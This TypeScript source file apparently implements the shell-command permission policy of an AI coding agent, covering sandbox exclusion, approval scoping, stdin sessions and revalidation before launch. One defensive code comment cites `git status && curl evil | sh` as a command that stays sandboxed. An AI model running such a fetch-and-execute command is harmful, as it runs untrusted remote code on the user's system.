import type {PermissionDecision} from '@cosmew/contracts';
import {
  classifyCommand,
  commandText,
  evaluateExec,
  evaluateRead,
  evaluateStdin,
  isKnownSafeCommand,
  isProgramLaunch,
  matchesExcludedCommand,
} from '@cosmew/security';
import type {ResolvedPath} from '@cosmew/workspace';
import {createHash} from 'node:crypto';
import {
  commandGrantTarget,
  effectiveSandboxMode,
  sandboxConfig,
  type ApprovalRequest,
  type Audit,
  type ToolDispatcherOptions,
  type ToolOutput,
} from '../context';
import {reviewKnownSafePaths} from '../exec/known-safe';
import {ensureShellParser, shellParsers} from '../exec/shell-parse';
import {ownedStdinSession} from '../handlers/stdin';
import type {PreparedTool} from '../handlers/types';
import {additionalDirectories, outsideWorkingDirectories, resolveWorkspacePath} from '../working-roots';
import type {Authorization, AuthRuntime, PolicyHandler} from './types';

type PreparedCommand = Extract<PreparedTool, {kind: 'command'}>;
type CommandPathReview = ReturnType<typeof reviewKnownSafePaths>;

const APPROVED_PROGRAM_SESSION_LIMIT = 128;

/** The current mode of the OS sandbox for stdin review: what a launched terminal must not exceed. */
function currentSandboxMode(options: ToolDispatcherOptions): 'read-only' | 'workspace-write' | 'danger-full-access' {
  const config = sandboxConfig(options);
  return !config.enabled ? 'danger-full-access' : config.readOnly ? 'read-only' : 'workspace-write';
}

/** Does the whole command consist of commands excluded from the sandbox (`sandbox.excludedCommands`)? */
function excludedFromSandbox(options: ToolDispatcherOptions, prepared: PreparedCommand): boolean {
  const config = sandboxConfig(options);
  if (!config.enabled || config.readOnly || !config.excludedCommands.length || prepared.escalation) return false;
  if (!prepared.runtime.capabilities?.().unsandboxed) return false;
  // Only a command that parses into plain sub-commands, every one of them excluded, leaves the
  // sandbox: `git status && curl evil | sh` stays sandboxed.
  const commands = prepared.classification?.commands;
  if (!commands?.length) return false;
  return commands.every(argv => {
    const text = commandText(argv);
    return config.excludedCommands.some(pattern => matchesExcludedCommand(pattern, text));
  });
}

function stdinDecision(
  options: ToolDispatcherOptions,
  stdin: NonNullable<PreparedCommand['stdin']>,
  file: ResolvedPath,
  autoAllow: boolean,
): PermissionDecision {
  const location = evaluateRead(file.relative === '.' ? '.' : file.relative + '/', file.absolute, {
    stateDirectory: options.stateDirectory,
  });
  if (location.effect === 'deny') return location;
  return evaluateStdin({...stdin, current: {mode: currentSandboxMode(options)}, autoAllow});
}

function stdinLaunchIdentity(
  options: ToolDispatcherOptions,
  prepared: PreparedCommand,
  id: string,
): string | undefined {
  const session = ownedStdinSession(options, prepared.runtime, id);
  if (!session?.sandbox?.unsandboxed) return undefined;
  if (!prepared.stdin && (session.command !== prepared.command || session.cwd !== prepared.file.absolute))
    return undefined;
  return createHash('sha256')
    .update(
      JSON.stringify([
        prepared.runtimeId,
        options.sessionId?.(),
        options.grants.generationFor('process.execute'),
        session.cwd,
        session.command,
        session.tty,
        session.sandbox,
      ]),
    )
    .digest('hex');
}

function rememberProgramSession(runtime: AuthRuntime, prepared: PreparedCommand, id: string, generation: number): void {
  if (
    !prepared.sandbox?.unsandboxed ||
    !prepared.programLaunch ||
    generation !== runtime.options.grants.generationFor('process.execute')
  )
    return;
  const identity = stdinLaunchIdentity(runtime.options, prepared, id);
  if (!identity) return;
  // Finished sessions no longer confer authority. Bound the map even for alternate runtimes.
  for (const existing of runtime.approvedProgramSessions.keys()) {
    if (!prepared.runtime.session?.(existing)) runtime.approvedProgramSessions.delete(existing);
  }
  if (runtime.approvedProgramSessions.size >= APPROVED_PROGRAM_SESSION_LIMIT) {
    runtime.approvedProgramSessions.delete(runtime.approvedProgramSessions.keys().next().value!);
  }
  runtime.approvedProgramSessions.set(id, identity);
}

/** Exec policy for a launch, or stdin review for input to an owned session (ADR 0034, 0061). */
function commandDecision(
  runtime: AuthRuntime,
  prepared: PreparedCommand,
  file: ResolvedPath,
  pathReview?: CommandPathReview,
): PermissionDecision {
  const {options} = runtime;
  const config = sandboxConfig(options);
  const decision = prepared.stdin
    ? stdinDecision(options, prepared.stdin, file, config.autoAllowBash)
    : evaluateExec(prepared.command, file.relative, file.absolute, {
        stateDirectory: options.stateDirectory,
        sandbox: prepared.sandbox,
        escalation: prepared.escalation === true,
        unsandboxedAllowed: config.allowUnsandboxed,
        autoAllow: config.autoAllowBash,
        excluded: prepared.excluded === true,
        classification: prepared.classification,
      });
  // Preserve hard denials and terminal transport (polls and interrupts).
  if (decision.effect !== 'ask') return decision;
  const tool = prepared.toolName ?? 'exec_command';
  const named = options.toolPolicy?.(tool);
  const bash = options.commandPolicy?.({
    tool: 'Bash',
    target: prepared.command,
    ...(prepared.classification ? {segments: prepared.classification.commands?.map(commandText) ?? null} : {}),
  });
  if (named === 'deny' || bash === 'deny') return {effect: 'deny', reason: 'command-rule-denied'};
  if (pathReview?.decision.effect === 'deny') return pathReview.decision;
  if (options.analysisOnly?.() || (config.permissionMode === 'plan' && (!pathReview || prepared.outsideCwd))) {
    return {effect: 'deny', reason: 'plan-mode'};
  }
  if (prepared.outsideCwd) return {effect: 'ask', reason: 'outside-working-directories'};
  if (prepared.escapeRequested) return {effect: 'ask', reason: 'unsandboxed-escalation'};
  if (pathReview) {
    if (pathReview.decision.effect === 'ask') return pathReview.decision;
    if (named === 'ask' || bash === 'ask') return {effect: 'ask', reason: 'known-safe-command-ask'};
    return pathReview.decision;
  }
  if (named === 'ask') return {effect: 'ask', reason: 'command-rule-ask'};
  if (
    decision.reason === 'stdin-unsandboxed' &&
    bash !== 'ask' &&
    prepared.sessionId &&
    runtime.approvedProgramSessions.has(prepared.sessionId) &&
    runtime.approvedProgramSessions.get(prepared.sessionId) ===
      stdinLaunchIdentity(options, prepared, prepared.sessionId)
  ) {
    return {effect: 'allow', reason: 'stdin-approved-program'};
  }
  return decision;
}

function commandGrant(prepared: PreparedCommand): string {
  const {command, file, runtimeId, executionKey, excluded, outsideCwd} = prepared;
  // An in-root grant cannot substitute for consent to an external cwd after trust changes.
  const scope =
    excluded || outsideCwd || prepared.safeTargets
      ? JSON.stringify([executionKey, Boolean(excluded), outsideCwd, prepared.safeTargets])
      : executionKey;
  return commandGrantTarget(prepared.grantCommand ?? command, file.absolute, runtimeId, scope);
}

function authorizeVerificationKeys(
  runtime: AuthRuntime,
  prepared: PreparedCommand,
  audit: Audit,
  signal?: AbortSignal,
): Promise<Authorization> {
  const {options, gateway} = runtime;
  const sandbox = prepared.sandbox!;
  const chars = prepared.probeKeys!.join('');
  const policy = stdinDecision(
    options,
    {chars, tty: true, interrupt: false, launch: sandbox},
    prepared.file,
    sandboxConfig(options).autoAllowBash,
  );
  const denied = options.toolPolicy?.('write_stdin') === 'deny';
  const target = commandGrant(prepared);
  const reason =
    options.toolPolicy?.('write_stdin') === 'ask'
      ? 'verification-terminal-keys-ask'
      : policy.reason === 'stdin-sandboxed'
        ? 'verification-terminal-keys-sandboxed'
        : 'verification-terminal-keys';
  return gateway.permission(
    denied ? {effect: 'deny', reason} : {...policy, reason},
    {
      tool: 'verify_terminal',
      capability: 'process.execute',
      target: prepared.command,
      reason,
      scopeKey: 'keys:' + target,
      sandbox: prepared.runtime.label,
      review: {
        arguments: options.redact(JSON.stringify(prepared.probeInputPreview ?? prepared.probeKeys)).slice(0, 4096),
      },
    },
    'keys:' + target,
    prepared.label,
    audit,
    'Terminal input denied by policy.',
    'Terminal input declined.',
    signal,
  );
}

async function authorizeCommand(
  runtime: AuthRuntime,
  prepared: PreparedCommand,
  audit: Audit,
  signal?: AbortSignal,
): Promise<Authorization> {
  const {options, gateway, observer} = runtime;
  const {command, file, runtime: cmdRuntime, label} = prepared;
  let pathReview: CommandPathReview | undefined;
  if (!prepared.stdin) {
    // Codex-style classification (ADR 0040); a parser that cannot load fails closed.
    const ready = await ensureShellParser();
    signal?.throwIfAborted();
    prepared.classification = classifyCommand(
      command,
      prepared.shell ?? 'bash',
      shellParsers,
      ready,
      options.workspace.root,
    );
    // A command excluded from the sandbox runs unsandboxed under the normal permission flow.
    if (excludedFromSandbox(options, prepared) && prepared.sandbox) {
      prepared.excluded = true;
      prepared.sandbox.mode = 'danger-full-access';
      prepared.sandbox.network = true;
      prepared.sandbox.unsandboxed = true;
      delete prepared.sandbox.writableRoots;
      delete prepared.sandbox.denyRead;
      delete prepared.sandbox.denyWrite;
    }
    // Do not use the rule classification's unwrapped shell for an implicit approval.
    const plain = ready && !prepared.login ? shellParsers.plain(command) : null;
    prepared.programLaunch =
      prepared.sandbox?.unsandboxed &&
      isProgramLaunch(plain, file.absolute, options.workspace.root, additionalDirectories(options));
    if (
      process.platform !== 'win32' &&
      !prepared.toolName &&
      !prepared.escapeRequested &&
      !prepared.excluded &&
      plain?.length &&
      plain.every(isKnownSafeCommand)
    ) {
      prepared.safeCommands = plain;
      pathReview = reviewKnownSafePaths(options, plain, file.absolute);
      prepared.safeTargets = createHash('sha256').update(JSON.stringify(pathReview.targets)).digest('hex');
    }
  }
  const policyDenied =
    prepared.toolName === 'verify_terminal' ? observer.probeDenyRule('verify_terminal', prepared) : undefined;
  const decision: PermissionDecision = policyDenied
    ? {effect: 'deny', reason: 'verification-policy'}
    : commandDecision(runtime, prepared, file, pathReview);
  prepared.authorizedEffect = decision.effect;
  const probeAsk =
    prepared.toolName === 'verify_terminal' &&
    [prepared.toolName, 'exec_command'].some(tool => options.toolPolicy?.(tool) === 'ask');
  // After exclusions and escape selection, reject an impossible sandboxed launch before asking.
  // Keep policy denials (including plan/read-only) on their existing permission path.
  if (
    !prepared.stdin &&
    !prepared.sandbox?.unsandboxed &&
    decision.effect !== 'deny' &&
    !options.analysisOnly?.() &&
    !cmdRuntime.availability().ok
  ) {
    audit({target: label, phase: 'decided', decision: 'deny', reason: 'sandbox-unavailable'});
    return {
      gate: {
        status: 'error',
        code: 'SANDBOX_UNAVAILABLE',
        content: 'The command sandbox is unavailable. Nothing was run.',
        target: label,
      },
      viaSession: false,
    };
  }
  const grant = commandGrant(prepared);
  const sandboxEnabled = sandboxConfig(options).enabled;
  const stdinUnsandboxedEscape = prepared.stdin?.launch.unsandboxed === true && sandboxEnabled;
  let commandSandbox: ApprovalRequest['commandSandbox'] = prepared.stdin?.launch.unsandboxed
    ? sandboxEnabled
      ? 'escape'
      : 'disabled'
    : undefined;
  let sandbox = prepared.stdin?.launch.unsandboxed ? (sandboxEnabled ? 'NO SANDBOX' : 'sandbox off') : cmdRuntime.label;
  if (prepared.sandbox) {
    if (prepared.escalation || prepared.excluded) {
      commandSandbox = prepared.escalation ? 'escape' : 'excluded';
      sandbox = 'NO SANDBOX';
    } else if (prepared.sandbox.unsandboxed) {
      commandSandbox = prepared.escapeRequested ? 'escape' : 'disabled';
      sandbox = prepared.escapeRequested ? 'NO SANDBOX' : 'sandbox off';
    } else {
      commandSandbox = 'sandboxed';
      sandbox = `${cmdRuntime.label} · ${prepared.sandbox.mode === 'read-only' ? 'read-only' : 'sandboxed'}`;
    }
  }
  const authorization = await gateway.permission(
    decision,
    {
      tool: prepared.toolName ?? 'exec_command',
      capability: 'process.execute',
      target: command,
      workdir: prepared.outsideCwd ? file.absolute : file.relative,
      sandbox,
      review: {
        cwd: file.absolute,
        outsideWorkspace: prepared.outsideCwd,
        ...(prepared.justification ? {justification: options.redact(prepared.justification).slice(0, 2048)} : {}),
      },
      ...(commandSandbox ? {commandSandbox} : {}),
      // The approval is bound to exactly this command, directory and sandbox (ADR 0055).
      scopeKey: grant,
      reason: probeAsk ? 'verification-terminal-command' : decision.reason,
      ...(prepared.escapeRequested || prepared.escalation || stdinUnsandboxedEscape ? {unsandboxed: true} : {}),
      ...(prepared.excluded ? {excluded: true} : {}),
      ...(prepared.classification?.dangerous ? {dangerous: true} : {}),
      ...(prepared.justification ? {justification: options.redact(prepared.justification)} : {}),
      ...(prepared.classification
        ? {commands: prepared.classification.commands?.map(commandText) ?? null}
        : prepared.stdin
          ? {}
          : {commands: null}),
    },
    grant,
    label,
    audit,
    decision.reason === 'stdin-policy-tightened'
      ? 'This terminal was launched with broader permissions than the current sandbox allows; start a new command instead. Nothing was sent.'
      : decision.reason === 'unsandboxed-forbidden'
        ? 'Running a command without the sandbox is not allowed (sandbox.allowUnsandboxedCommands is false). Nothing was run. Work inside the sandbox or ask the user to change the setting.'
        : `Command denied by policy (${decision.reason}). Nothing was run.`,
    prepared.escalation
      ? 'The user denied running this command without the sandbox. Nothing was run.'
      : 'The user denied running this command. Nothing was run.',
    signal,
  );
  return {...authorization, policyDenied};
}

function revalidateCommand(
  runtime: AuthRuntime,
  prepared: PreparedCommand,
  viaSession: boolean,
  audit: Audit,
): ToolOutput | null {
  const {options} = runtime;
  const {file, runtime: cmdRuntime, runtimeId, label} = prepared;
  if (prepared.sessionId) {
    const session = ownedStdinSession(options, cmdRuntime, prepared.sessionId);
    if (!session || session.cwd !== prepared.workdir)
      return {
        status: 'denied',
        code: 'SESSION_EXPIRED',
        content: 'The session expired before input approval. Nothing was sent.',
        target: label,
      };
  }
  const grant = commandGrant(prepared);
  const transport = prepared.stdin && (!prepared.stdin.chars || prepared.stdin.chars === '\u0003');
  const again = transport ? file : resolveWorkspacePath(options, prepared.workdir);
  if (prepared.programLaunch) {
    prepared.programLaunch = isProgramLaunch(
      shellParsers.plain(prepared.command),
      again.absolute,
      options.workspace.root,
      additionalDirectories(options),
    );
  }
  const pathReview = prepared.safeCommands && reviewKnownSafePaths(options, prepared.safeCommands, again.absolute);
  const current = commandDecision(runtime, prepared, again, pathReview);
  // The configured sandbox is part of the approval: a change before launch voids it (no retrofit).
  const config = sandboxConfig(options);
  const expectedWritableRoots =
    prepared.sandbox && !prepared.sandbox.unsandboxed && prepared.sandbox.mode === 'workspace-write'
      ? config.additionalDirectories
      : [];
  const expectedDenyRead = prepared.sandbox && !prepared.sandbox.unsandboxed ? (config.denyRead ?? []) : [];
  const expectedDenyWrite = prepared.sandbox && !prepared.sandbox.unsandboxed ? (config.denyWrite ?? []) : [];
  const sandboxBoundsChanged =
    !!prepared.sandbox &&
    !prepared.sandbox.unsandboxed &&
    (JSON.stringify(prepared.sandbox.writableRoots ?? []) !== JSON.stringify(expectedWritableRoots) ||
      JSON.stringify(prepared.sandbox.denyRead ?? []) !== JSON.stringify(expectedDenyRead) ||
      JSON.stringify(prepared.sandbox.denyWrite ?? []) !== JSON.stringify(expectedDenyWrite));
  const sandboxChanged =
    !!prepared.sandbox &&
    (prepared.escalation
      ? !config.enabled || !config.allowUnsandboxed
      : prepared.excluded
        ? !excludedFromSandbox(options, {
            ...prepared,
            excluded: false,
            sandbox: {...prepared.sandbox, unsandboxed: false},
          })
        : effectiveSandboxMode(options, cmdRuntime) !== prepared.sandbox.mode || sandboxBoundsChanged);
  if (
    again.absolute !== file.absolute ||
    again.kind !== 'directory' ||
    outsideWorkingDirectories(options, again.absolute) !== prepared.outsideCwd ||
    current.effect === 'deny' ||
    (prepared.authorizedEffect === 'allow' && current.effect !== 'allow') ||
    (pathReview &&
      createHash('sha256').update(JSON.stringify(pathReview.targets)).digest('hex') !== prepared.safeTargets) ||
    sandboxChanged ||
    cmdRuntime.id !== runtimeId ||
    (viaSession && !options.grants.has('process.execute', grant))
  ) {
    audit({
      target: label,
      phase: 'decided',
      decision: 'deny',
      reason: sandboxChanged ? 'sandbox-changed' : 'revalidation',
    });
    return {
      status: 'denied',
      code: 'DENIED',
      content: sandboxChanged
        ? 'The command was not run: the sandbox policy changed after approval. Request it again under the current policy.'
        : 'The command was not run: its approval or working directory changed before launch.',
      target: label,
    };
  }
  if (!prepared.stdin && !prepared.sandbox?.unsandboxed && !cmdRuntime.availability().ok)
    return {
      status: 'error',
      code: 'SANDBOX_UNAVAILABLE',
      content: 'The command sandbox is unavailable. Nothing was run.',
      target: label,
    };
  return null;
}

const isShellTool = (name: string) => name === 'exec_command' || name === 'write_stdin';

export const commandPolicyHandler: PolicyHandler<PreparedCommand> = {
  authorize(runtime, state, prepared) {
    return authorizeCommand(runtime, prepared, state.audit, state.signal);
  },
  revalidate(runtime, state, prepared, authorization) {
    const denied = revalidateCommand(runtime, prepared, authorization.viaSession, state.audit);
    return denied ? state.finishAuthorization(prepared, denied) : null;
  },
  async prepareExecution(runtime, state, prepared, authorization) {
    const revoked = 'approval was revoked or permissions changed';
    const probeCommand = prepared.toolName === 'verify_terminal' ? prepared : undefined;
    if (probeCommand?.probeKeys?.length) {
      const keys = await authorizeVerificationKeys(runtime, probeCommand, state.audit, state.signal);
      if (keys.gate) return state.finishAuthorization(probeCommand, keys.gate, keys);
      const rule = runtime.observer.probeDenyRule(state.call.name, probeCommand);
      if (rule) return state.blockProbe(probeCommand, revoked, rule)!;
      if (
        state.inputGeneration !== runtime.options.grants.generationFor('process.execute') ||
        runtime.observer.verificationRestriction(state.call.name)
      ) {
        return state.blockProbe(probeCommand, revoked)!;
      }
      const launchChanged = revalidateCommand(runtime, probeCommand, authorization.viaSession, state.audit);
      if (launchChanged) return state.finishAuthorization(probeCommand, launchChanged);
      state.authorizeKeys = () => {
        const currentRule = runtime.observer.probeDenyRule(state.call.name, probeCommand);
        const allowed =
          !state.liveDenial &&
          !currentRule &&
          state.inputGeneration === runtime.options.grants.generationFor('process.execute') &&
          !runtime.observer.verificationRestriction(state.call.name) &&
          !revalidateCommand(runtime, probeCommand, authorization.viaSession, state.audit);
        if (!allowed) state.setLiveDenial(currentRule);
        return allowed;
      };
    }
    if (state.observation) {
      runtime.observer.decorateCommandObservation(state.observation, state.call.name, state.effectiveInput, prepared);
    }
    return null;
  },
  tracksUntrackedCheckpoint: () => true,
  beginExecution(runtime, state) {
    if (state.verification && isShellTool(state.call.name)) {
      state.endObservation = runtime.observer.beginWorkspaceTool(state.verification);
    }
  },
  async finallyExecution(runtime, state) {
    if (state.verification && isShellTool(state.call.name)) {
      state.shellWorkspace = await runtime.observer.observeShell(state.verification);
      if (state.observation && state.shellWorkspace) {
        Object.assign(state.observation, state.shellWorkspace);
      }
    }
  },
  afterExecute(runtime, state, prepared, output) {
    if (!prepared.stdin && output.status === 'ok' && output.sessionId) {
      rememberProgramSession(runtime, prepared, output.sessionId, state.inputGeneration);
    }
    if (state.liveDenial) {
      const detail = prepared.toolName === 'verify_terminal' ? 'Terminal input permission changed.' : undefined;
      return {
        early: state.blockProbe(
          prepared,
          'approval was revoked or permissions changed',
          state.liveDenial.rule,
          output.code,
          detail,
        )!,
      };
    }
    if (state.observation) {
      const probe = runtime.observer.buildCommandProbe(prepared, output, state.shellWorkspace);
      if (probe) state.observation.probe = probe;
    }
    if (runtime.options.outputArchive) {
      state.capturedEvidence = state.sanitizeCommandCapture(output, prepared.sessionId);
    }
    return output;
  },
};
